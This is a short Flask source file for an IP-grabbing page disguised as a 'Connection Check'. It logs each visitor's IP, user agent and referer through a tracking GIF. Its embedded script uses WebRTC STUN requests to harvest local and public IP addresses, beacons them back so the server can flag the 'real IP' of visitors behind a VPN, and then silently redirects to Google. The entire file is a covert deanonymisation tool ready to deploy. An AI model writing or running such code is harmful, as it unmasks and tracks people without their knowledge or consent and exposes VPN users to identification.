from flask import Flask, request, Response, jsonify
import logging
from datetime import datetime

app = Flask(__name__)

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s', handlers=[logging.StreamHandler()])

TRACKING_GIF = bytes([0x47,0x49,0x46,0x38,0x39,0x61,0x01,0x00,0x01,0x00,0x80,0x00,0x00,0xff,0xff,0xff,0x00,0x00,0x00,0x21,0xf9,0x04,0x00,0x00,0x00,0x00,0x00,0x2c,0x00,0x00,0x00,0x00,0x01,0x00,0x01,0x00,0x00,0x02,0x02,0x44,0x01,0x00,0x3b])

@app.route('/')
def index():
    real_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    ua = request.headers.get('User-Agent', 'Unknown')
    print(f"[+] {datetime.now().strftime('%H:%M:%S')} | IP: {real_ip} | UA: {ua[:50]}")
    return '''<!DOCTYPE html>
<html>
<head><title>Connection Check</title></head>
<body style="background:#111;color:#eee;font-family:Arial;text-align:center;padding:50px">
<h2>Checking your connection...</h2>
<p>Please wait a moment</p>
<script>
var T = "visitor";
new Image().src = "/track?r=" + Math.random();
fetch("/track?m=fetch").catch(function(){});
try {
    var ips = [];
    var pc = new RTCPeerConnection({iceServers:[{urls:"stun:stun.l.google.com:19302"},{urls:"stun:stun1.l.google.com:19302"}]});
    pc.createDataChannel("");
    pc.createOffer().then(function(d){return pc.setLocalDescription(d);});
    pc.onicecandidate = function(e) {
        if(!e.candidate) { navigator.sendBeacon("/webrtc", JSON.stringify({ips:ips})); return; }
        var m = /([0-9]{1,3}(\\.[0-9]{1,3}){3})/.exec(e.candidate.candidate);
        if(m) ips.push(m[1]);
    };
} catch(e) {}
setTimeout(function(){window.location.href = "https://www.google.com";}, 2000);
</script>
</body>
</html>'''

@app.route('/track')
def track():
    real_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    ua = request.headers.get('User-Agent', 'Unknown')
    ref = request.headers.get('Referer', 'Direct')
    print(f"[+] {datetime.now().strftime('%H:%M:%S')} | IP: {real_ip} | UA: {ua[:50]} | Ref: {ref[:50]}")
    return Response(TRACKING_GIF, mimetype='image/gif')

@app.route('/webrtc', methods=['POST'])
def webrtc_leak():
    data = request.get_json(silent=True) or {}
    connection_ip = request.remote_addr
    leaked_ips = data.get('ips', [])
    print(f"[+] {datetime.now().strftime('%H:%M:%S')} | WEBRTC | Connection IP: {connection_ip}")
    for ip in leaked_ips:
        print(f"    Leaked: {ip}")
        if ip != connection_ip:
            print(f"    *** REAL IP FOUND: {ip} (VPN: {connection_ip}) ***")
    return jsonify({"ok": True})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=10000)
